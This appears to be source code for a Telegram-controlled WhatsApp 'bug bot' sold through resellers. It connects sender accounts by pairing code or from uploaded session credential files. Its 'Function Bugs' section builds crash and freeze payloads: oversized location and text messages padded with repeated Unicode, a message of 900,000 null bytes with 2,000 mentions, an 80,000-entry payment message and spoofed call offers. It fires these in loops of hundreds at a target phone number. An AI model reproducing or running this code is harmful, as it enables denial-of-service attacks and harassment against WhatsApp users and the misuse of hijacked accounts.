const {
   consoleDye
} = require("../database/consoleDye")
const {
   Boom
} = require('@hapi/boom');
const chalk = require('chalk');
const { Markup } = require("telegraf");
const fs = require("fs")
const pino = require('pino');
const path = require("path")
const sleep = async (ms) => { return new Promise(resolve => setTimeout(resolve, ms));
}
const config = require("../config.js");
const crypto = require('crypto');
const {
  getUsers,
  handleBuatKey,
  buatKeyState,
  handleUserMessage,
  handleRoleCallback,
  handleListKey,
  handleDelKey,
  handleAddDurasi,
  handleAddReseller,
  handleDelReseller,
  handleListReseller,
  isOwner,
  isReseller,
  handleStart,
  setupMenu
} = require("./function");


const {
    default: makeWASocket,
    makeInMemoryStore,
    useMultiFileAuthState,
    useSingleFileAuthState,
    initInMemoryKeyStore,
    fetchLatestBaileysVersion,
    makeWASocket: WASocket,
    AuthenticationState,
    BufferJSON,
    downloadContentFromMessage,
    downloadAndSaveMediaMessage,
    generateWAMessage,
    generateWAMessageContent,
    generateWAMessageFromContent,
    generateMessageID, 
    generateRandomMessageId,   
    prepareWAMessageMedia,
    getContentType,
    mentionedJid,
    relayWAMessage,
    templateMessage,
    InteractiveMessage,
    Header,
    MediaType,
    MessageType,
    MessageOptions,
    MessageTypeProto,
    WAMessageContent,
    WAMessage,
    WAMessageProto,
    WALocationMessage,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMediaUpload,
    WAMessageStatus,
    WA_MESSAGE_STATUS_TYPE,
    WA_MESSAGE_STUB_TYPES,
    Presence,
    emitGroupUpdate,
    emitGroupParticipantsUpdate,
    GroupMetadata,
    WAGroupMetadata,
    GroupSettingChange,
    areJidsSameUser,
    ChatModification,
    getStream,
    isBaileys,
    jidDecode,
    processTime,
    ProxyAgent,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    Browsers,
    Browser,
    WAFlag,
    WAContextInfo,
    WANode,
    WAMetric,
    Mimetype,
    MimetypeMap,
    MediaPathMap,
    DisconnectReason,
    MediaConnInfo,
    ReconnectMode,
    AnyMessageContent,
    waChatKey,
    WAProto,
    proto,
    BaileysError,
    fetchLatestWaWebVersion,
    encodeWAMessage,
    encodeSignedDeviceIdentity
} = require("baileys");



let socket
/*CODE RESTRICTION*/
const waitingForNumber = new Map();
const pendingConnect = new Map(); // track users who are inputting numbers
const sessions = new Map();
const reconnectAttempts = new Map();
const pairingTimeouts = new Map();
const sessions_dir = "./sessions";
const file_session = "./database/library/Active.json";
/*CODE RESTRICTION*/
let isConnected = false
/*CODE RESTRICTION*/
const MAX_RECONNECT_ATTEMPTS = 15;
const PAIRING_TIMEOUT_MS = 60 * 1000; 
const startSenderDuration = async (durationHours, target, taskFn) => {
   const totalDurationMs = durationHours * 60 * 60 * 1000;
   const startTime = Date.now();
   let count = 0;
   const logProgress = () => {
      const elapsed = Date.now() - startTime;
      const percent = ((elapsed / totalDurationMs) * 100).toFixed(2);
   };
   const progressInterval = setInterval(logProgress, 10_000);
   const sendNext = async () => {
      if (Date.now() - startTime >= totalDurationMs) {
         clearInterval(progressInterval);
         console.log(consoleDye.bgGreen.black(`✅ Complete. Total messages sent: ${count}`));
         return;
      }
      try {
         if (count < 800) {
            await taskFn();
            count++;
            setTimeout(sendNext, 100);
         } else {
            count = 0;
            setTimeout(sendNext, 100);
         }
      } catch (error) {
         console.error(consoleDye.bgRed.white(`❌ Error: ${error.message}`));
         setTimeout(sendNext, 100);
      }
   };
   console.log(consoleDye.cyan(`🚀 Starting sending for ${durationHours} hours to ${target}...`));
   sendNext();
};
const logger = {
   info: (message, data = '') => {
      console.log(consoleDye.blue('ℹ️') + consoleDye.white(` ${message}`), consoleDye.gray(data));
   },
   success: (message, data = '') => {
      console.log(consoleDye.green('✅') + consoleDye.white(` ${message}`), consoleDye.green(data));
   },
   warning: (message, data = '') => {
      console.log(consoleDye.yellow('⚠️') + consoleDye.white(` ${message}`), consoleDye.yellow(data));
   },
   error: (message, error = null) => {
      console.log(consoleDye.red('❌') + consoleDye.white(` ${message}`));
      if (error) {
         console.log(consoleDye.red('   └─'), consoleDye.white.bgRed(` ${error.message || error} `));
      }
   },
   connection: (number, status) => {
      const statusColors = {
         'connecting': consoleDye.yellow('🔄'),
         'open': consoleDye.green('🟢'),
         'close': consoleDye.red('🔴'),
         'reconnecting': consoleDye.cyan('⏮️')
      };
      console.log(statusColors[status] || consoleDye.gray('⚪'), consoleDye.cyan(`[${number}]`), consoleDye.white(status));
   },
   separator: (char = '═', length = 60, color = 'cyan') => {
      console.log(consoleDye[color](char.repeat(length)));
   }
};
const removeFromActive = (BotNumber) => {
   logger.warning(`Delete number ${BotNumber} from active list`);
   try {
      const list = fs.existsSync(file_session) ? JSON.parse(fs.readFileSync(file_session)) : [];
      const updatedList = list.filter(num => num !== BotNumber);
      fs.writeFileSync(file_session, JSON.stringify(updatedList));
      sessions.get(BotNumber).end();
      sessions.delete(BotNumber);
      reconnectAttempts.delete(BotNumber);
      const sessionDir = sessionPath(BotNumber);
      if (fs.existsSync(sessionDir)) {
         fs.rmSync(sessionDir, {
            recursive: true,
            force: true
         });
         logger.info(`Session directory ${sessionDir} successfully deleted`);
      }
      logger.success(`Number ${BotNumber} successfully removed from active list`);
   } catch (error) {
      logger.error(`Failed to delete number ${BotNumber} from active list`, error);
   }
};
const saveActive = (BotNumber) => {
   logger.info(`Save active number: ${BotNumber}`);
   const list = fs.existsSync(file_session) ? JSON.parse(fs.readFileSync(file_session)) : [];
   if (!list.includes(BotNumber)) {
      list.push(BotNumber);
      fs.writeFileSync(file_session, JSON.stringify(list));
      logger.success(`Number ${BotNumber} successfully saved to active list`);
   } else {
      logger.info(`Number ${BotNumber} already on active list`);
   }
};
const sessionPath = (BotNumber) => {
   const dir = path.join(sessions_dir, `device${BotNumber}`);
   if (!fs.existsSync(dir)) {
      fs.mkdirSync(dir, {
         recursive: true
      });
      logger.info(`Session directory created: ${dir}`);
   }
   return dir;
};
const initializeWhatsAppConnections = async () => {
   try {
      logger.info('🚀 Starting WhatsApp connection initialization...');
      if (!fs.existsSync(file_session)) {
         logger.warning('Active.json file not found, no active sessions');
         return;
      }
      const activeNumbers = JSON.parse(fs.readFileSync(file_session));
      logger.info(`Found ${consoleDye.yellow.bold(activeNumbers.length)} active WhatsApp session`);
      if (activeNumbers.length === 0) {
         logger.warning('There are no active numbers to connect to');
         return;
      }
      for (const BotNumber of activeNumbers) {
         logger.info(`Connecting WhatsApp: ${consoleDye.cyan.bold(BotNumber)}`);
         try {
            const { version, isLatest } = await fetchLatestWaWebVersion();
            const sessionDir = sessionPath(BotNumber);
            const {
               state,
               saveCreds
            } = await useMultiFileAuthState(sessionDir);
            socket = makeWASocket({
               auth: state,
               printQRInTerminal: false,
               logger: pino({
                  level: "silent"
               }),
               version: version,
               browser: ["Ubuntu","Chrome","20.0.00"],
               connectTimeoutMs: 60000,
               defaultQueryTimeoutMs: 0,
               keepAliveIntervalMs: 10000,
               generateHighQualityLinkPreview: true,
               retryRequestDelayMs: 250,
               emitOwnEvents: true
            });
            await new Promise((resolve, reject) => {
               socket.ev.on("connection.update", async ({
                  connection,
                  lastDisconnect
               }) => {
                  logger.connection(BotNumber, connection);
                  if (connection === "open") {
                     logger.success(`Bot ${consoleDye.cyan.bold(BotNumber)} successfully connected!`);
                     sessions.set(BotNumber, socket);
                     reconnectAttempts.delete(BotNumber);
                     return resolve();
                  }
                  if (connection === "close") {
                     const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
                     if (shouldReconnect) {
                        const attempts = reconnectAttempts.get(BotNumber) || 0;
                        if (attempts < MAX_RECONNECT_ATTEMPTS) {
                           reconnectAttempts.set(BotNumber, attempts + 1);
                           logger.warning(`Connection ${BotNumber} disconnected, trying to reconnect... (${attempts + 1}/${MAX_RECONNECT_ATTEMPTS})`);
                           return await initializeWhatsAppConnections();
                        } else {
                           logger.error(`Connection ${BotNumber} failed after ${MAX_RECONNECT_ATTEMPTS} attempts, remove from active list`);
                           removeFromActive(BotNumber);
                           return reject(new Error(`Max reconnect attempts reached for ${BotNumber}`));
                        }
                     } else {
                        logger.error(`Connection ${BotNumber} closed (logged out)`);
                        removeFromActive(BotNumber);
                        return reject(new Error("Connection lost"));
                     }
                  }
               });
               socket.ev.on("creds.update", saveCreds);
            });
         } catch (error) {
            logger.error(`Failed to connect ${BotNumber}`, error);
            removeFromActive(BotNumber);
         }
      }
      logger.success(`All WhatsApp connections successfully initialized`);
   } catch (err) {
      logger.warning(`Error: ${err}`);
   }
};
// ======= CONNECT WHATSAPP =======
const connectToWhatsApp = async (BotNumber, chatId, ctx) => {
  try {
    logger.info(`Starting a WhatsApp connection for a number: ${consoleDye.cyan.bold(BotNumber)}`);
    const sessionDir = sessionPath(BotNumber);
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

    let statusMessage = await ctx.reply(makeConnectingStatus(BotNumber), {
      parse_mode: "Markdown"
    });

    const editStatus = async (text, reply_markup = null) => {
      try {
        await ctx.telegram.editMessageText(
          chatId,
          statusMessage.message_id,
          undefined,
          text,
          {
            parse_mode: "Markdown",
            ...(reply_markup && { reply_markup })
          }
        );
      } catch (e) {
        logger.error("Failed to edit status message", e);
      }
    };
    const { version, isLatest } = await fetchLatestWaWebVersion();
    const socket = makeWASocket({
      auth: state,
      printQRInTerminal: false,
      logger: pino({ level: "silent" }),
      version: version,
      browser: ["Ubuntu", "Chrome", "20.0.0,0"],
      connectTimeoutMs: 60000,
      defaultQueryTimeoutMs: 0,
      keepAliveIntervalMs: 10000,
      generateHighQualityLinkPreview: true,
      retryRequestDelayMs: 250,
      emitOwnEvents: true
    });

    let isConnected = false;
    let pairingCodeSent = false;

    const setupPairingTimeout = () => {
      const timeoutId = setTimeout(async () => {
        if (!isConnected && pairingCodeSent) {
          logger.warning(`Timeout pairing code for ${BotNumber} (1 minute), delete connection`);
          await editStatus(makeTimeoutStatus(BotNumber));
          if (fs.existsSync(sessionDir)) fs.rmSync(sessionDir, { recursive: true, force: true });
          if (socket) socket.end();
          pairingTimeouts.delete(BotNumber);
        }
      }, PAIRING_TIMEOUT_MS);
      pairingTimeouts.set(BotNumber, timeoutId);
    };

    socket.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
      logger.connection(BotNumber, connection);

      if (connection === "close") {
        const code = lastDisconnect?.error?.output?.statusCode;
        if (pairingTimeouts.has(BotNumber)) {
          clearTimeout(pairingTimeouts.get(BotNumber));
          pairingTimeouts.delete(BotNumber);
        }
        if (code >= 500 && code < 600) {
          logger.warning(`Server error (${code}), reconnecting...`);
          await editStatus(makeReconnectingStatus(BotNumber));
          return await connectToWhatsApp(BotNumber, chatId, ctx);
        }
        if (!isConnected) {
          logger.error(`Connection failed to ${BotNumber}`);
          await editStatus(makeFailedStatus(BotNumber));
          return fs.rmSync(sessionDir, { recursive: true, force: true });
        }
      }

      if (connection === "open") {
        isConnected = true;
        if (pairingTimeouts.has(BotNumber)) {
          clearTimeout(pairingTimeouts.get(BotNumber));
          pairingTimeouts.delete(BotNumber);
        }
        sessions.set(BotNumber, socket);
        saveActive(BotNumber);
        logger.success(`${BotNumber} successfully connected and saved!`);
        return await editStatus(makeSuccessStatus(BotNumber));
      }

      if (connection === "connecting") {
        await new Promise(r => setTimeout(r, 1000));
        try {
          if (!fs.existsSync(`${sessionDir}/creds.json`)) {
            logger.info(`Request pairing code for ${BotNumber}...`);
            const code = await socket.requestPairingCode(BotNumber, "AAAAAAAA");
            const formatted = code.match(/.{1,4}/g)?.join("-") || code;
            logger.success(`Pairing code generated: ${consoleDye.yellow.bold(formatted)}`);
            pairingCodeSent = true;
            setupPairingTimeout();

            const codeData = makePairingCode(BotNumber, formatted);
            await ctx.telegram.editMessageText(
              chatId,
              statusMessage.message_id,
              undefined,
              codeData.text,
              { parse_mode: "Markdown", reply_markup: codeData.reply_markup }
            );
          }
        } catch (err) {
          logger.error("Error requesting pairing code", err);
          await editStatus(makeErrorStatus(BotNumber, err.message));
        }
      }
    });

    socket.ev.on("creds.update", saveCreds);
    return socket;
  } catch (err) {
    logger.warning(`Error: ${err}`);
  }
};

// ======= STATUS MESSAGES =======
const makeConnectingStatus = (number) => `🔄 Connecting to number ${number}`;
const makeReconnectingStatus = (number) => `🔄 Reconnecting to number ${number}`;
const makeSuccessStatus = (number) => `✅ Successfully connected to number ${number}`;
const makeFailedStatus = (number) => `❌ An error occurred while connecting to the number ${number}`;
const makeErrorStatus = (number, error) => `❌ An error occurred while connecting to the number ${number}`;
const makeTimeoutStatus = (number) => `⏰ Time out for number ${number}\nPairing code not entered within 1 minute`;
const makePairingCode = (number, code) => ({
  text: `⌛ Successfully sent pairing code
📱 Number: ${number.padEnd(15)}
🔐 Code:  ${code.padEnd(15)}
⏰ Time: ${new Date().toLocaleTimeString('id-ID')}
⚠️ Enter the code within 1 minute or the connection will be deleted.`,
  reply_markup: {
    inline_keyboard: [
      [{ text: "📋 Copy Code", callback_data: `copy|${code}` }]
    ]
  }
});

// ======= HANDLER REQPAIR =======
async function handelreqpair(ctx) {
  const chatId = ctx.chat.id;
  if (!(isOwner(ctx.from.id) || await isReseller(ctx.from.id)))
    return ctx.reply("❌ Only owner or reseller can access!");
  waitingForNumber.set(chatId, true);

  await ctx.reply(
    "📱 Please enter the number you want to pair.\n\nPress ❌ if you want to cancel.",
    {
      reply_markup: { inline_keyboard: [[{ text: "❌ Cancel", callback_data: "cancel_pairing" }]] },
      parse_mode: "Markdown"
    }
  );
}

// ======= HANDLER CALLBACK =======
async function handleCallback(ctx) {
  if (!ctx.callbackQuery) return;
  const chatId = ctx.chat.id;
  const messageId = ctx.callbackQuery.message.message_id;
  const data = ctx.callbackQuery.data;

  if (data === "cancel_pairing") {
    waitingForNumber.delete(chatId);
    await ctx.telegram.editMessageText(chatId, messageId, undefined, "❌ Pairing cancelled.");
  }
}

// ======= HANDLER TEXT =======
async function handleText(ctx) {
  const chatId = ctx.chat.id;
  const userId = ctx.from.id;
  
  if (!(isOwner(ctx.from.id) || await isReseller(ctx.from.id)))
    return ctx.reply("❌ Only owner or reseller can access!");
    
  if (!waitingForNumber.has(chatId)) return;

  const number = ctx.message.text.trim();
  if (!/^\d{8,15}$/.test(number)) {
    return ctx.reply("⚠️ Invalid number! Minimum 8 digits, maximum 15 digits.");
  }

  if (pendingConnect.has(userId)) {
    return ctx.reply("⚠️ You are currently in pairing process, please wait a moment...");
  }

  pendingConnect.set(userId, true);
  waitingForNumber.delete(chatId);

  await ctx.reply(`🔄 Starting connection for number *${number}*...`, { parse_mode: "Markdown" });

  try {
    await connectToWhatsApp(number, chatId, ctx);
  } catch (err) {
    ctx.reply(`❌ Failed to connect: ${err.message}`);
  } finally {
    pendingConnect.delete(userId);
  }
}
// Handler listwa
async function handleListwa(ctx) {
  if (!(isOwner(ctx.from.id) || await isReseller(ctx.from.id)))
    return ctx.reply("❌ Only owner or reseller can access!");
    
  if (sessions.size === 0) {
    return ctx.reply("⚠️ No active WhatsApp.");
  }

  let text = "📋 *List of Active WhatsApp:*\n";
  for (const num of sessions.keys()) {
    text += `- ${num}\n`;
  }

  ctx.reply(text, { parse_mode: "Markdown" });
}

// Handler delwa
async function handleDelwa(ctx) {
  if (!(isOwner(ctx.from.id) || await isReseller(ctx.from.id)))
    return ctx.reply("❌ Only owner or reseller can access!");
    
  const args = ctx.message.text.split(" ");
  if (args.length < 2) {
    return ctx.reply("⚠️ Wrong format!\nUse: `/delwa <number>`", {
      parse_mode: "Markdown"
    });
  }

  const number = args[1];
  try {
    removeFromActive(number);
    ctx.reply(`✅ Number *${number}* successfully removed from session.`, {
      parse_mode: "Markdown"
    });
  } catch (err) {
    ctx.reply(`❌ Failed to delete: ${err.message}`);
  }
}


async function handleTakeSender(ctx) {
  const chatId = ctx.chat.id;

  if (!(isOwner(ctx.from.id) || await isReseller(ctx.from.id)))
    return ctx.reply("❌ Only owner or reseller can access!");

  const requestMsg = await ctx.reply(
    "📂 Please send WhatsApp session file (.json).\n\nPress ❌ to cancel.",
    {
      parse_mode: "Markdown",
      reply_markup: { inline_keyboard: [[{ text: "❌ Cancel", callback_data: "cancel_takesender" }]] }
    }
  );

  waitingForNumber.set(chatId, { step: "request_file", requestMsg });
}

async function processTakeSenderMessage(ctx) {
  const chatId = ctx.chat.id;

  if (!(isOwner(ctx.from.id) || await isReseller(ctx.from.id)))
    return ctx.reply("❌ Only owner or reseller can access!");

  if (!ctx.message.document) return;

  // make sure file is json
  if (!ctx.message.document.file_name.endsWith(".json")) {
    return ctx.reply("⚠️ File must be in *JSON* format", { parse_mode: "Markdown" });
  }

  // Get json file (whatever name, will be saved as creds.json)
  const fileLink = await ctx.telegram.getFileLink(ctx.message.document.file_id);
  const fileBuffer = await (await fetch(fileLink.href)).arrayBuffer();
  const creds = JSON.parse(Buffer.from(fileBuffer).toString());

  // Get number automatically
  const number = creds?.me?.id?.split(":")[0] || null;
  if (!number) return ctx.reply("⚠️ Number not found in JSON file!");

  console.log(">>> Number from session:", number);

  // Make sure folder
  fs.mkdirSync(path.dirname(file_session), { recursive: true });

  // Update Active.json
 
  let list = [];
    try {
    if (fs.existsSync(file_session)) {
    list = JSON.parse(fs.readFileSync(file_session, "utf-8"));
    if (!Array.isArray(list)) list = []; // just in case if corrupted
    }
    } catch (err) {
  console.error("⚠️ Failed to read Active.json, reset to empty array:", err);
  list = [];
}

// Add new number if not already exists
if (!list.includes(number)) {
  list.push(number);
  fs.writeFileSync(file_session, JSON.stringify(list, null, 2));
  console.log(`✅ Number ${number} added to Active.json`);
} else {
  console.log(`⚠️ Number ${number} already exists in Active.json`);
}

  // Save as creds.json in folder according to number
  const saveDir = sessionPath(number);
  fs.mkdirSync(saveDir, { recursive: true });
  fs.writeFileSync(path.join(saveDir, "creds.json"), JSON.stringify(creds, null, 2));

  await ctx.reply(`✅ Number *${number}* successfully added!`, { parse_mode: "Markdown" });

  await initializeWhatsAppConnections();
}

async function cancelTakeSender(ctx) {
  const chatId = ctx.chat.id;
  if (!waitingForNumber.has(chatId)) return;

  waitingForNumber.delete(chatId);
  await ctx.editMessageText("❌ /takesender process cancelled.");
}



/* Function Bugs */
async function autosync(socket, X) {
    try {
    let devices = (
        await socket.getUSyncDevices([X], false, false)
    ).map(({ user, device }) => `${user}:${device || ''}@s.whatsapp.net`);

    await socket.assertSessions(devices);

    let createMutex = () => {
        let map = {};
        return {
            mutex(key, fn) {
                map[key] ??= { task: Promise.resolve() };
                map[key].task = (async prev => {
                    try { await prev; } catch {}
                    return fn();
                })(map[key].task);
                return map[key].task;
            }
        };
    };

    let mutexManager = createMutex();
    let mergeBuffer = buf => Buffer.concat([Buffer.from(buf), Buffer.alloc(8, 1)]);
    let originalCreateParticipantNodes = socket.createParticipantNodes.bind(socket);
    let encodeMsg = socket.encodeWAMessage?.bind(socket);

    socket.createParticipantNodes = async (recipientJids, message, extraAttrs, dsmMessage) => {
        if (!recipientJids.length) return { nodes: [], shouldIncludeDeviceIdentity: false };

        let patched = await (socket.patchMessageBeforeSending?.(message, recipientJids) ?? message);
        let mapped = Array.isArray(patched)
            ? patched
            : recipientJids.map(jid => ({ recipientJid: jid, message: patched }));

        let { id: meId, lid: meLid } = socket.authState.creds.me;
        let decodedLidUser = meLid ? jidDecode(meLid)?.user : null;
        let shouldIncludeDeviceIdentity = false;

        let nodes = await Promise.all(mapped.map(async ({ recipientJid: jid, message: msg }) => {
            let { user: targetUser } = jidDecode(jid);
            let { user: ownPnUser } = jidDecode(meId);
            let isOwnUser = targetUser === ownPnUser || targetUser === decodedLidUser;
            let isSelf = jid === meId || jid === meLid;

            if (dsmMessage && isOwnUser && !isSelf) msg = dsmMessage;

            let bytes = mergeBuffer(encodeMsg ? encodeMsg(msg) : encodeWAMessage(msg));

            return mutexManager.mutex(jid, async () => {
                let { type, ciphertext } = await socket.signalRepository.encryptMessage({ jid, data: bytes });
                if (type === 'pkmsg') shouldIncludeDeviceIdentity = true;
                return {
                    tag: 'to',
                    attrs: { jid },
                    content: [{ tag: 'enc', attrs: { v: '2', type, ...extraAttrs }, content: ciphertext }]
                };
            });
        }));

        return { nodes: nodes.filter(Boolean), shouldIncludeDeviceIdentity };
    };

    let { nodes: destinations, shouldIncludeDeviceIdentity } =
        await socket.createParticipantNodes(devices, { conversation: "y" }, { count: '0' });

    let callNode = {
        tag: "call",
        attrs: { to: X, id: socket.generateMessageTag(), from: socket.user.id },
        content: [{
            tag: "offer",
            attrs: {
                "call-id": crypto.randomBytes(16).toString("hex").slice(0, 64).toUpperCase(),
                "call-creator": socket.user.id
            },
            content: [
                { tag: "audio", attrs: { enc: "opus", rate: "16000" } },
                { tag: "audio", attrs: { enc: "opus", rate: "8000" } },
                {
                    tag: "video",
                    attrs: {
                        orientation: "0",
                        screen_width: "1920",
                        screen_height: "1080",
                        device_orientation: "0",
                        enc: "vp8",
                        dec: "vp8"
                    }
                },
                { tag: "net", attrs: { medium: "3" } },
                { tag: "capability", attrs: { ver: "1" }, content: new Uint8Array([1, 5, 247, 9, 228, 250, 1]) },
                { tag: "encopt", attrs: { keygen: "2" } },
                { tag: "destination", attrs: {}, content: destinations },
                ...(shouldIncludeDeviceIdentity
                    ? [{
                        tag: "device-identity",
                        attrs: {},
                        content: encodeSignedDeviceIdentity(socket.authState.creds.account, true)
                    }]
                    : [])
            ]
        }]
    };

    await socket.sendNode(callNode);
    await socket.sendNode(callNode);
    
         } catch (err) {
            console.error(err);
         }
         
        };


async function payment2(socket, X) {
  const sos = Array.from({ length: 80000 }).reduce(
    y => ({
      requestPaymentMessage: {}
    }),
    {}
  )

  const payload = {
    ephemeralMessage: {
      message: sos
    }
  }

  await socket.relayMessage(
    X,
    payload,
    {}
  )
}

async function InVsSwIphone(socket, X, ptcp = true) {
    try {
        const locationMessage = {
            degreesLatitude: -9.09999262999,
            degreesLongitude: 199.99963118999,
            jpegThumbnail: null,
            name: "RennXiter" + "𑇂𑆵𑆴𑆿".repeat(15000),
            address: "RennXiter" + "𑇂𑆵𑆴𑆿".repeat(5000),
            url: `https://lol.crazyapple.${"𑇂𑆵𑆴𑆿".repeat(25000)}.com`,
        };

        const msg = generateWAMessageFromContent(
            X,
            { viewOnceMessage: { message: { locationMessage } } },
            {}
        );

        await socket.relayMessage(
            X,
            { groupStatusMessageV2: { message: msg.message } },
            ptcp
                ? { messageId: msg.key.id, participant: { jid: X } }
                : { messageId: msg.key.id }
        );
    } catch (err) {
        console.error(err);
    }
}

async function iNvsExTendIos(socket, X, ptcp = true) {
    const extendedTextMessage = {
        text: "𝐒͢𝐢͡༑𝐗 ⍣᳟ 𝐕̸𝐨͢𝐢͡𝐝͜𝐄͝𝐭͢𝐂 🐉 \n\n 🫀 creditos : t.me/whiletry" + "𑇂𑆵𑆴𑆿".repeat(15000),
        matchedText: "https://t.me/RennXiter",
        description: "RennXiter" + "𑇂𑆵𑆴𑆿".repeat(15000),
        title: "𝐒͢𝐢͡༑𝐗 ᭯ 𝐕̸𝐨͢𝐢͡𝐝͜𝐄͝𝐭͢𝐂 ☇ 𝐆͡𝐞͜𝐓𝐒̬༑͡𝐮͢𝐗፝𝐨〽️" + "𑇂𑆵𑆴𑆿".repeat(15000),
        previewType: "NONE",
        jpegThumbnail: null,
        placeholderKey: {
            remoteJid: "0@s.whatsapp.net",
            fromMe: false,
            id: "ABCDEF1234567890"
        }
    };

    const msg = generateWAMessageFromContent(
        X,
        { viewOnceMessage: { message: { extendedTextMessage } } },
        {}
    );

    await socket.relayMessage(X, {
        groupStatusMessageV2: {
            message: msg.message
        }
    }, ptcp ? { messageId: msg.key.id, participant: { jid: X } } : { messageId: msg.key.id });
}

async function InVisDelayLoc(socket, X, ptcp = true) {
   
        let msg = generateWAMessageFromContent(X, {
            interactiveResponseMessage: {
                contextInfo: {
                    mentionedJid: Array.from({ length: 2000 }, (_, y) => `6285983729${y + 1}@s.whatsapp.net`)
                },
                body: {
                    text: "𖣂᳟༑ᜌ ̬     ͠⤻𝐌𝐀𝐒𝐓𝐄𝐑 ( 𖣂 ) 𝐒͓͛𝐔͢𝐏𝐄ʺ͜𝐑𝐈ͦ𝐎͓𝐑  ⃜    ᭨᳟᪳",
                    format: "DEFAULT"
                },
                nativeFlowResponseMessage: {
                    name: "galaxy_message",
                    paramsJson: `{\"flow_cta\":\"${"\u0000".repeat(900000)}\"}}`,
                    version: 3
                }
            }
        }, {});

        await socket.relayMessage(X, {
            groupStatusMessageV2: {
                message: msg.message
            }
        }, ptcp ? { messageId: msg.key.id, participant: { jid: X } } : { messageId: msg.key.id });
    }



  // ===== FUNGSI BUG STANDALONE =====

async function androidTravasBug(targetNumber) {
  if (sessions.size === 0) {
    throw new Error("Tidak ada session WhatsApp aktif!");
  }
 
  const [number, socket] = sessions.entries().next().value;
  
  if (!socket || !socket.user) {
    throw new Error("Session WhatsApp tidak valid!");
  }
  
  const target = `${targetNumber}@s.whatsapp.net`;
  
  console.log(`[ANDROID TRAVAS] Menjalankan ke ${targetNumber}`);
  
  try {
    (async () => {  
    for (let i = 0; i < 200; i++) {
    
      await autosync(socket, target);
     
      if (i % 20 === 0) {
        await new Promise(resolve => setTimeout(resolve, 50));
      }
    }
    } )();
    
    console.log(`[ANDROID TRAVAS] Selesai!`);
    return { success: true, target: targetNumber };
    
  } catch (error) {
    console.error(`[ANDROID TRAVAS ERROR]`, error);
    throw error;
  }
}

async function androidDelayBug(targetNumber) {
  if (sessions.size === 0) {
    throw new Error("Tidak ada session WhatsApp aktif!");
  }
  
  const [number, socket] = sessions.entries().next().value;
  
  if (!socket || !socket.user) {
    throw new Error("Session WhatsApp tidak valid!");
  }
  
  const target = `${targetNumber}@s.whatsapp.net`;
  
  console.log(`[ANDROID DELAY] Menjalankan ke ${targetNumber}`);
  
  try {
    (async () => { 
    await payment2(socket, target);
    for (let i = 0; i < 500; i++) {
      
      await InVisDelayLoc(socket, target);
      

      if (i % 40 === 0) {
        await new Promise(resolve => setTimeout(resolve, 50));
      }
    }
    } )(); 
    
    console.log(`[ANDROID DELAY] Selesai!`);
    return { success: true, target: targetNumber };
    
  } catch (error) {
    console.error(`[ANDROID DELAY ERROR]`, error);
    throw error;
  }
}

async function iosTravasBug(targetNumber) {
  if (sessions.size === 0) {
    throw new Error("nothing activesession WhatsApp l!");
  }
  
  const [number, socket] = sessions.entries().next().value;
  
  if (!socket || !socket.user) {
    throw new Error("Session WhatsApp not valid!");
  }
  
  const target = `${targetNumber}@s.whatsapp.net`;
  
  console.log(`[IOS TRAVAS] Menjalankan ke ${targetNumber}`);
  
  try {
    (async () => {
    for (let i = 0; i < 100; i++) {
      await InVsSwIphone(socket, target);
      
      if (i % 20 === 0) {
        await new Promise(resolve => setTimeout(resolve, 50));
      }
    }
    } )();
    
    console.log(`[IOS TRAVAS] Selesai!`);
    return { success: true, target: targetNumber };
    
  } catch (error) {
    console.error(`[IOS TRAVAS ERROR]`, error);
    throw error;
  }
}


module.exports = {
   connectToWhatsApp,
   initializeWhatsAppConnections,
   saveActive,
   removeFromActive,
   sessionPath,
   sessions,
   handelreqpair,
   handleTakeSender,
   processTakeSenderMessage,
   cancelTakeSender,
   handleCallback,
   handleText,
   handleListwa,
   waitingForNumber,
   handleDelwa,
  androidTravasBug,
  androidDelayBug,
  iosTravasBug
   
}